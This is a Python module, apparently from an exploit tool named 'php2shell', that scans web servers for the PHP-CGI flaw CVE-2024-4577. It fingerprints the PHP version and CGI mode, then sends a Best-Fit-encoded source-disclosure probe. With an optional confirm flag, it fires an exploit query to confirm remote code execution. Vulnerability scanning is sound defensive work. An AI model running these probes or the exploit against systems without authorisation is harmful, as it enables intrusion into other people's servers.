"""Vulnerability detection pipeline for CVE-2024-4577."""

from __future__ import annotations

import logging
from dataclasses import dataclass, field

from php2shell.core.encoder import BestFitEncoder
from php2shell.core.payloads import PayloadFactory
from php2shell.core.transport import HTTPTransport
from php2shell.scanner.fingerprint import ServerFingerprint

logger = logging.getLogger("php2shell")

VULNERABLE_RANGES: list[tuple[tuple[int, int, int], tuple[int, int, int]]] = [
    # (min_version_inclusive, max_version_exclusive_of_fix)
    # PHP 8.3.x < 8.3.8
    ((8, 3, 0), (8, 3, 8)),
    # PHP 8.2.x < 8.2.20
    ((8, 2, 0), (8, 2, 20)),
    # PHP 8.1.x < 8.1.29
    ((8, 1, 0), (8, 1, 29)),
]

EOL_MAJOR_MINOR: set[tuple[int, int]] = {
    (5, 0), (5, 1), (5, 2), (5, 3), (5, 4), (5, 5), (5, 6),
    (7, 0), (7, 1), (7, 2), (7, 3), (7, 4),
    (8, 0),
}


@dataclass
class CheckResult:
    name: str
    passed: bool
    detail: str


@dataclass
class ScanResult:
    target: str
    php_version: str | None = None
    server: str | None = None
    cgi_mode: bool = False
    vulnerable: bool = False
    confidence: float = 0.0
    checks: list[CheckResult] = field(default_factory=list)


def _parse_version(version_str: str) -> tuple[int, int, int] | None:
    parts = version_str.split(".")
    if len(parts) < 3:
        return None
    try:
        return (int(parts[0]), int(parts[1]), int(parts[2].split("-")[0]))
    except ValueError:
        return None


def _is_version_vulnerable(version: tuple[int, int, int]) -> bool:
    major_minor = (version[0], version[1])
    if major_minor in EOL_MAJOR_MINOR:
        return True
    for range_min, range_fix in VULNERABLE_RANGES:
        if range_min <= version < range_fix:
            return True
    return False


class VulnerabilityDetector:
    def __init__(self, transport: HTTPTransport | None = None):
        self.transport = transport or HTTPTransport()
        self.fingerprinter = ServerFingerprint(self.transport)
        self.encoder = BestFitEncoder()

    def scan(self, target: str, confirm: bool = False) -> ScanResult:
        result = ScanResult(target=target)
        confidence = 0.0

        # Stage 1: Fingerprint
        fp = self.fingerprinter.fingerprint(target)
        result.php_version = fp.php_version
        result.server = fp.server
        result.cgi_mode = fp.cgi_mode

        if fp.php_version:
            parsed = _parse_version(fp.php_version)
            if parsed and _is_version_vulnerable(parsed):
                result.checks.append(CheckResult(
                    "PHP Version", True,
                    f"PHP/{fp.php_version} is in vulnerable range",
                ))
                confidence += 0.3
            elif parsed:
                result.checks.append(CheckResult(
                    "PHP Version", False,
                    f"PHP/{fp.php_version} is patched",
                ))
            else:
                result.checks.append(CheckResult(
                    "PHP Version", False,
                    f"Could not parse version: {fp.php_version}",
                ))
        else:
            result.checks.append(CheckResult(
                "PHP Version", False, "PHP version not detected in headers",
            ))

        # Stage 2: CGI mode detection
        if fp.cgi_mode:
            result.checks.append(CheckResult("CGI Mode", True, "PHP-CGI detected"))
            confidence += 0.2
        else:
            result.checks.append(CheckResult(
                "CGI Mode", False,
                "CGI mode not detected (may use mod_php/FPM)",
            ))

        # Stage 3: Best-Fit bypass probe
        query = self.encoder.encode_flag("-s")
        probe_url = f"{target}?{query}"
        resp = self.transport.send_get(probe_url)
        if resp.success and ("<?php" in resp.body or "<?=" in resp.body):
            result.checks.append(CheckResult(
                "Best-Fit Bypass", True,
                "Source disclosure via Best-Fit encoded -s flag",
            ))
            confidence += 0.3
        else:
            result.checks.append(CheckResult(
                "Best-Fit Bypass", False,
                "No source disclosure detected",
            ))

        # Stage 4: Confirmation (opt-in)
        if confirm:
            probe_body = PayloadFactory.check_probe()
            marker = PayloadFactory.check_marker()
            exploit_query = self.encoder.build_exploit_query()
            resp = self.transport.send_exploit(target, exploit_query, probe_body)
            if marker in resp.body:
                result.checks.append(CheckResult(
                    "Exploit Confirmation", True,
                    "RCE confirmed via harmless echo probe",
                ))
                confidence += 0.2
            else:
                result.checks.append(CheckResult(
                    "Exploit Confirmation", False,
                    "Exploit probe did not return expected marker",
                ))
        else:
            result.checks.append(CheckResult(
                "Exploit Confirmation", False,
                "Skipped (use --confirm to enable)",
            ))

        result.confidence = min(confidence, 1.0)
        result.vulnerable = confidence >= 0.5
        return result
